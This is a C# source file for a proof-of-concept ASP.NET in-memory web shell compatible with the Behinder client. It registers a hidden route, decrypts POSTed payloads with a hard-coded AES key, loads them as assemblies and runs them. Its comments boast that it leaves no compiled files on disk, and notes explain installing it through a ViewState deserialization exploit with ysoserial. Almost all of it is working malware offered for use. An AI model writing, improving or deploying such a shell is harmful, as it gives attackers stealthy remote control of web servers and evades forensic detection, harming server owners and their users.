using System;
using System.IO;
using System.Reflection;
using System.Text;
using System.Web;
using System.Web.Routing;
using System.Web.SessionState;

// RouteBase-based Behinder memory shell — ZERO compile-cache landing.
//
// Why this exists: the VirtualPathProvider approach serves *aspx source*, so ASP.NET runs it
// through BuildManager, which writes `<page>.compiled` + `App_Web_*.dll` into
// Temporary ASP.NET Files. Here nothing is page source: the route claims the URL and returns
// a real IHttpHandler, so the page compiler never runs (verified: 0 new files after requests).
//
// Verified end-to-end with Behinder 4.07 and 4.1 official clients,
// TransProtocol id=-1 (GUI "默认"), doConnect + runCmd("whoami") both OK.
//
// Known limitation: id=28 (Base64+AES-ECB) is NOT supported yet. See notes at the bottom.

public class RtShell : RouteBase
{
    public const string Key = "e45e329feb5d925b";     // UTF8(md5("rebeyond")[0:16])
    public static string Marker = "/rt3/";
    public static string LogPath = @"C:\inetpub\wwwroot\upload\_rt4.txt";

    public static void L(string s)
    {
        if (LogPath == null) return;
        try { File.AppendAllText(LogPath, DateTime.Now.ToString("HH:mm:ss.fff") + " " + s + "\r\n"); } catch { }
    }

    static RtShell()
    {
        try
        {
            RouteTable.Routes.Insert(0, new RtShell());
            L("registered routes=" + RouteTable.Routes.Count);
        }
        catch (Exception ex) { L("register EX " + ex.Message); }
    }

    public override RouteData GetRouteData(HttpContextBase hcBase)
    {
        string path = hcBase.Request.AppRelativeCurrentExecutionFilePath.ToLowerInvariant();
        if (!path.Contains(Marker)) return null;
        L("claim " + path);
        return new RouteData(this, new ShellRouteHandler());
    }

    public override VirtualPathData GetVirtualPath(RequestContext rc, RouteValueDictionary v) { return null; }

    public class ShellRouteHandler : IRouteHandler
    {
        public IHttpHandler GetHttpHandler(RequestContext rc) { return new ShellHandler(); }
    }

    // IRequiresSessionState is essential: U reads the AES key from Session[0].
    public class ShellHandler : IHttpHandler, IRequiresSessionState
    {
        public bool IsReusable { get { return false; } }

        public void ProcessRequest(HttpContext ctx)
        {
            L("--- req " + ctx.Request.HttpMethod + " len=" + ctx.Request.ContentLength);
            try
            {
                if (ctx.Request.HttpMethod != "POST") { ctx.Response.End(); return; }

                // --- Page host ---------------------------------------------------------
                // U.fillRequest casts its host to System.Web.UI.Page. Build one WITHOUT
                // letting it resolve a page tree (clear HttpContext during the ctor).
                HttpContext saved = HttpContext.Current;
                BarePage host;
                try { HttpContext.Current = null; host = new BarePage(); }
                finally { HttpContext.Current = saved; }
                host.SetContext(ctx);

                ctx.Session["k"] = Key;

                byte[] body = new byte[ctx.Request.ContentLength];
                ctx.Request.InputStream.Read(body, 0, body.Length);
                byte[] plain = DecryptAny(body);
                L("decrypted " + plain.Length + " mode=" + LastMode);

                Assembly asm = Assembly.Load(plain);
                object o = asm.CreateInstance("U");
                ctx.Response.ContentType = "application/octet-stream";
                o.Equals(host);
                L("done");
            }
            catch (System.Threading.ThreadAbortException) { throw; }
            catch (Exception ex) { L("EX " + ex.GetType().Name + ": " + ex.Message); L(ex.StackTrace); }
        }
    }

    // Page host that satisfies `(Page)obj` and Page.get_Request/get_Response/get_Session.
    public class BarePage : System.Web.UI.Page
    {
        // U reflects these off the host object (the aspx page used to provide them).
        public byte[] Decrypt(byte[] data) { return RtShell.DecryptAny(data); }
        public byte[] Encrypt(byte[] data) { return RtShell.Encrypt(data); }

        public void SetContext(HttpContext ctx)
        {
            // Page._context holds the HttpContext; Page.Response/Request are separate fields.
            FieldInfo fc = typeof(System.Web.UI.Page).GetField("_context",
                BindingFlags.NonPublic | BindingFlags.Instance);
            if (fc != null) fc.SetValue(this, ctx);
            FieldInfo fr = typeof(System.Web.UI.Page).GetField("_response",
                BindingFlags.NonPublic | BindingFlags.Instance);
            if (fr != null) fr.SetValue(this, ctx.Response);
            FieldInfo fq = typeof(System.Web.UI.Page).GetField("_request",
                BindingFlags.NonPublic | BindingFlags.Instance);
            if (fq != null) fq.SetValue(this, ctx.Request);
        }
    }

    // ---- cipher: legacy CBC (GUI default) first, then default_aes ECB ----
    public static string LastMode = "";
    static readonly string[] Keys = new string[] { Key, "e45e329feb5d925b" };

    public static byte[] DecryptAny(byte[] data)
    {
        Exception last = null;
        foreach (string k in Keys)
            foreach (string mode in new string[] { "cbc", "ecb" })
                try
                {
                    byte[] plain = mode == "cbc" ? CbcDec(k, data) : EcbDec(k, data);
                    HttpContext c = HttpContext.Current;
                    if (c != null && c.Session != null)
                    {
                        c.Session["bkey"] = k;
                        c.Session["bmode"] = mode;
                    }
                    LastMode = mode;
                    return plain;
                }
                catch (Exception ex) { last = ex; }
        throw last;
    }

    static byte[] EcbDec(string k, byte[] d)
    {
        d = Convert.FromBase64String(Encoding.UTF8.GetString(d));
        var aes = new System.Security.Cryptography.RijndaelManaged();
        aes.Mode = System.Security.Cryptography.CipherMode.ECB;
        aes.Key = Encoding.UTF8.GetBytes(k);
        aes.Padding = System.Security.Cryptography.PaddingMode.PKCS7;
        return aes.CreateDecryptor().TransformFinalBlock(d, 0, d.Length);
    }

    static byte[] CbcDec(string k, byte[] d)
    {
        byte[] kb = Encoding.UTF8.GetBytes(k);
        var aes = new System.Security.Cryptography.RijndaelManaged();
        aes.Mode = System.Security.Cryptography.CipherMode.CBC;
        aes.Key = kb;
        aes.Padding = System.Security.Cryptography.PaddingMode.PKCS7;
        return aes.CreateDecryptor(kb, kb).TransformFinalBlock(d, 0, d.Length);
    }

    public static byte[] Encrypt(byte[] d)
    {
        HttpContext ctx = HttpContext.Current;
        string k = Key, mode = "ecb";
        try
        {
            if (ctx != null && ctx.Session != null)
            {
                object s = ctx.Session["bkey"]; if (s != null) k = s.ToString();
                object m = ctx.Session["bmode"]; if (m != null) mode = m.ToString();
            }
        }
        catch { }
        var aes = new System.Security.Cryptography.RijndaelManaged();
        byte[] kb = Encoding.UTF8.GetBytes(k);
        aes.Padding = System.Security.Cryptography.PaddingMode.PKCS7;
        if (mode == "cbc")
        {
            aes.Mode = System.Security.Cryptography.CipherMode.CBC;
            aes.Key = kb;
            return aes.CreateEncryptor(kb, kb).TransformFinalBlock(d, 0, d.Length);
        }
        aes.Mode = System.Security.Cryptography.CipherMode.ECB;
        aes.Key = kb;
        return Encoding.UTF8.GetBytes(Convert.ToBase64String(
            aes.CreateEncryptor().TransformFinalBlock(d, 0, d.Length)));
    }
}

/* ============================================================
   NOTES / OPEN ISSUES

   1) id=-1 (GUI "默认", LegacyCryptor) WORKS: doConnect=true, runCmd OK.
   2) id=28 (default_aes, Base64+AES-ECB) NOT yet working. Symptom:
        CryptographicException "要解密的数据的长度无效" raised by U.Decrypt
        (U's OWN Decrypt, not the host's) at U.fillParams -> U.init -> U.Equals.
      Cause: our ProcessRequest already consumed Request.InputStream to decrypt once,
      and U.fillParams calls BinaryRead again; the HttpInputStream window
      (_offset/_length/_pos on HttpInputStream over HttpRawUploadedContent) no longer
      yields the full original body. Rewinding _pos / resetting _offset+_length
      was tried and did not fix it.
      Next thing to try: do NOT read the stream at all before U runs — let U do the
      only read (U.Decrypt + U.fillParams both drive BinaryRead), and only fall back to
      our own decrypt if U fails.

   3) Getting the Page host:
      - `new Page()` throws if HttpContext.Current.Request is set, because the ctor
        tries to resolve the page tree. Set HttpContext.Current = null around it.
      - Page._context / Page._response / Page._request are the three fields to seed.
        Control has no writable Context; Page does the delegation.

   4) Session is NOT available in RouteBase.GetRouteData (it runs at
      PostResolveRequestCache, before AcquireRequestState). That is why the actual work
      is done in an IHttpHandler implementing IRequiresSessionState, which runs at
      ExecuteRequestHandler.

   5) Deploying this outside ViewState: registration still needs one code-exec primitive.
      The ViewState path uses the same installer trick as the VPP version:
      Assembly.Load(module) + RunClassConstructor(typeof(RtShell)).
      Add System.Web.Routing.dll to the ysoserial -c assembly list.

   6) This file is the POC, not yet integrated into nmg. To integrate:
      add Templates/BehinderRouteTemplate.cs with the same placeholders as
      BehinderPageTemplate ({{NAMESPACE}} {{CLASSNAME}} {{KEY}} {{PASSWORD}} {{MARKER}}),
      allow --shell behinder with --type route, and keep --type vpp as fallback.
   ============================================================ */
